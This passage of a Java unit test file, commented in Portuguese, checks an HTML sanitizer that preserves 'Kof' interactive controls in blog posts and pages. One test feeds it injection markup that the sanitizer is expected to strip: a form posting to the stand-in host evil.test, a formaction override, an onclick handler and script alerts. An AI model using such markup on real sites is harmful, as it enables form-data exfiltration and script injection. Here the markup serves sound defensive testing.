	void blogKofInteractiveControlsSurviveTheSanitizer() {
		// O post de blog e uma pagina inteira do autor, exibida no mesmo quadro isolado da Página:
		// os controles e os `data-*` do Kof chegam ao post publicado.
		String post = """
			<button type="button" data-kof-id="mais">+1</button>
			<span data-kof-id="total">0</span>
			<script type="text/kof">
			main() {
			  var total = 0
			  ui.onClick("mais", () -> {
			    total = total + 1
			    ui.setText("total", total)
			  })
			}
			</script>
			""";

		String clean = SafeHtml.requireBlogHtml(post);

		assertThat(clean).contains("<button").contains("data-kof-id=\"mais\"").contains("type=\"button\"")
			.contains("+1</button>").contains("<span data-kof-id=\"total\">0</span>")
			.contains("<script type=\"text/kof\">");
	}

	@Test
	void blogKofControlsKeepTheSameProtectionsAsThePage() {
		// O que continua barrado no blog: envio para fora, eventos, tipo de arquivo e script comum.
		String clean = SafeHtml.sanitizeBlogHtml("""
			<form action="https://evil.test/coletar" method="post" enctype="text/plain" target="_top"
			  data-kof-id="f"><input data-kof-id="arquivo" type="file">
			  <button type="submit" formaction="https://evil.test/y" onclick="alert(1)">ok</button></form>
			<script>alert(2)</script>
			""");

		assertThat(clean).contains("<form data-kof-id=\"f\">").contains("<button type=\"submit\">");
		assertThat(clean).doesNotContain("evil.test").doesNotContain("action=").doesNotContain("method=")
			.doesNotContain("enctype=").doesNotContain("target=").doesNotContain("formaction")
			.doesNotContain(" on").doesNotContain("file").doesNotContain("alert").doesNotContain("<script");
	}

	@Test
	void kofDataAttributesFollowTheirOwnElement() {
		// Regressao: a devolucao dos `data-*` alinhava as arvores lado a lado, e a limpeza que troca
		// tag por texto (aqui o `<meta>`, que fica de fora) desalinhava a lista — o `data-kof-id` da
		// `<form>` caia no `<p>` seguinte e o `ui` nao achava o formulario.
		String clean = SafeHtml.sanitizePageHtml("""
			<!doctype html><html><head><meta charset="utf-8"></head><body>
			<form data-kof-id="cadastro"><input data-kof-id="email" type="email"></form>
			<p data-kof-id="aviso" role="status"></p>
			<script type="text/kof">main() { ui.onSubmit("cadastro", () -> {}) }</script>
			""");

		assertThat(clean).contains("<form data-kof-id=\"cadastro\"><input data-kof-id=\"email\"")
			.contains("<p role=\"status\" data-kof-id=\"aviso\">");
	}
}
